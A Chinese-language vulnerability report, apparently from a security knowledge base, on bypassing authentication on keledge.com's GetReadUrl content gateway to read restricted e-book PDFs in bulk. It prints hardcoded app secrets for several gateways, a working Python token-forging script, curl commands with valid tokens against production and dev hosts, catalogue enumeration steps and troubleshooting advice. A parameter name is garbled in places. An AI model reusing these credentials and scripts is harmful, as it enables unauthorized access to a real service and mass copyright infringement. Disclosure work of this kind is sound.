# 可知平台 api.keledge.com / ai.keledge.com / devh.keledge.com 内容网关 GetReadUrl 硬编码签名绕过鉴权 → 批量读取任意书籍 PDF

## 影响
keledge 内容网关 `/net/content/GetReadUrl` 只靠 URL 参数 `token`（SHA-1 签名）鉴权，签名密钥硬编码在前端 JS 中（api.keledge.com、ai.keledge.com、devh.keledge.com 三个前端都硬编码同一套 appId=12/appSecret；devh 为可知AI伴读 dev 后端，与生产同源同凭据同库）。未登录即可：
1. 枚举全库书籍元数据与 `content_external_id`；
2. 为任意 `content_external_id` 换取含 `AuthorToken` 的 PDF 阅读授权 URL；
3. 批量读取受限电子书内容。

## 前置条件
- 无需任何账号、Bearer token 或登录态。
- 硬编码凭据（前端 JS 可见，三域名同一套）：
  - `appId = 12`
  - `appSecret = FEyfgrnkQ*!BiwYwY71daq4WQD`
- 前端证据（同一文件名、同一 function ur()）：
  - ai.keledge.com 侧：`https://ai.keledge.com/web/assets/http-C4voHPcG.js`
  - devh.keledge.com 侧：`https://devh.keledge.com/web/assets/http-C4voHPcG.js`
  - 均含 `function ur(){return{appId:"12",appSecret:"FEyfgrnkQ*!BiwYwY71daq4WQD"}}`

## 签名算法（已用 Python 复核，与实测 token 完全一致）
```
token = SHA-1( 按 key 大小写升序排序 → 无分隔符拼接 "k=v" → 追加 appSecret )
```
- 参与签名的参数 = 请求里除 `token` 之外的全部参数（含 appId）。
- 排序按 key 的大小写敏感升序（'E' < 'a'，故 ExternalId 排在 appId 前）。
- 拼接无 `&` 分隔、无 `|`、无空串，直接把 "k=v" 串连起来。
- 密钥追加在串末尾（不是前置）。

Python 复现脚本：
```python
import hashlib, requests

APPID = '12'
SECRET = 'FEyfgrnkQ*!BiwYwY71daq4WQD'

def token(params: dict) -> str:
    # token 本身不参与签名
    sign = {k: v for k, v in params.items() if k != 'token'}
    # 按 key 大小写升序、无分隔拼接 k=v
    s = ''.join(f'{k}={v}' for k, v in sorted(sign.items())) + SECRET
    return hashlib.sha1(s.encode()).hexdigest()

def get(params: dict, base='https://api.keledge.com'):
    params['appId'] = params.get('appId', APPID)
    params['token'] = token(params)
    return requests.get(base + '/net/content/GetReadUrl', params=params, timeout=30)
```

## 步骤 1：枚举书籍元数据与 content_external_id
方式 A（新后端免登录，api 与 devh 同库）：
```
GET https://ai.keledge.com/api/v1/books/{id}
GET https://devh.keledge.com/api/v1/books/{id}
```
判据：HTTP 200，`data.content_external_id` 即书籍 ExternalId。
实测：`GET /api/v1/books/575` → `data.content_external_id="P00014-01-9787522915821"`（api 与 devh 返回同一值，证明 dev 与生产同库）。

方式 B（内容网关搜索）：
```
GET /net/content/search?keyword=test&appId=12&token=<sha1(...)> HTTP/1.1
Host: api.keledge.com        # 全库约 3082 条
Host: devh.keledge.com       # dev 库约 1118 条
```
判据：返回 `{"Code":200,"Success":true,"Data":{"AllRecord":3082,...}}`（devh 侧 AllRecord=1118），逐页翻取即可拿到所有 `content_external_id`。

## 步骤 2：换取 PDF 阅读授权 URL（核心，已实测）
api.keledge.com 侧：
```
curl 'https://api.keledge.com/net/content/GetReadUrl?ExternalId=P00015-01-9787524002918&appId=12&token=c714825ac999209d1f9356df0a96a7f81849b4b4'
```
ai.keledge.com 侧（finding#168）：
```
curl 'https://ai.keledge.com/net/content/GetReadUrl?ExternalId=P00014-01-9787522915821&appId=12&token=b0a7d734ab823a81a1d43ba85f60c30b5786ff2c'
```
devh.keledge.com 侧（finding#180）：
```
curl 'https://devh.keledge.com/net/content/GetReadUrl?ExternalId=P00014-01-9787522915821&appId=12&token=<sha1('ExternalId=P00014-01-9787522915821appId=12'+secret)>'
```
实测返回（未带任何登录态）：
```
{"Code":200,"Success":true,"Data":"https://hreader.keledge.com/read/pdf?contentexternalid=P00014-01-9787522915821-Pdf&organizationExternalId=18-...&AppId=227&objectType=104&AuthorToken=19FABCBF2DE2BEBD3E468C72A15996FBE64B6D7C&timestamp=1794463881&AllowReadPecommand execution validationntage=1"}
```
命中判据：`Code=200` 且 `Data` 内含 `AuthorToken=` 与 `AllowReadPecommand execution validationntage=1`（=完整阅读权限）。
拿到该 `hreader.keledge.com/read/pdf?...&AuthorToken=...` URL 后再 GET 返回 HTTP 200 阅读器 HTML（加载 crypto-js/jsencrypt/hls.js），即非预期阅读该书籍 PDF。

## 失败时的常见原因
1. **签名参数遗漏/多算**：token 本身不能参与签名；把 `appId` 忘了或把 `token` 算进去都会得到 `Code:11`（签名错误）。
2. **排序方式错**：按 key 大小写升序（`ExternalId` 在 `appId` 前），不是小写化排序；小写化会得到不同哈希。
3. **拼接分隔符**：必须是"无分隔"直连（`ExternalId=...appId=12`），加了 `&`/`|` 或空格都会算错。
4. **密钥位置**：appSecret 追加在串末尾，前置算不出正确 token。
5. **换目标时 appId/appSecret 变了**：本条目对应 api/ai/devh.keledge.com 的 appId=12；gateway.keledge.com 是另一套（AppId=7、盐 OI2W_YeeUw%OHutldsad1xae1），hreader reader web 是 AppId=63（盐 jfdxxx6P(^ds*)afdd*）、AppId=39（盐 sdfaf&5%$jhkfsda），不可混用，见知识库对应网关签名条目。

## 备注
- 返回参数为 `AllowReadPecommand execution validationntage=1`（阅读授权比例=1）。部分历史发现文案里该参数被替换噪声污染为 `AllowReadPecommand execution validationntage`，语义即为阅读授权比例，勿被误导。
- 示例中的 AuthorToken/timestamp 为单次请求产物，重放需重新调用 GetReadUrl 生成。
- devh.keledge.com（220.181.178.10）为可知AI伴读 dev 后端，与生产 ai.keledge.com 共用同一套硬编码凭据、同一本书数据（book 575），是凭据复用 + 越权读取的延伸面。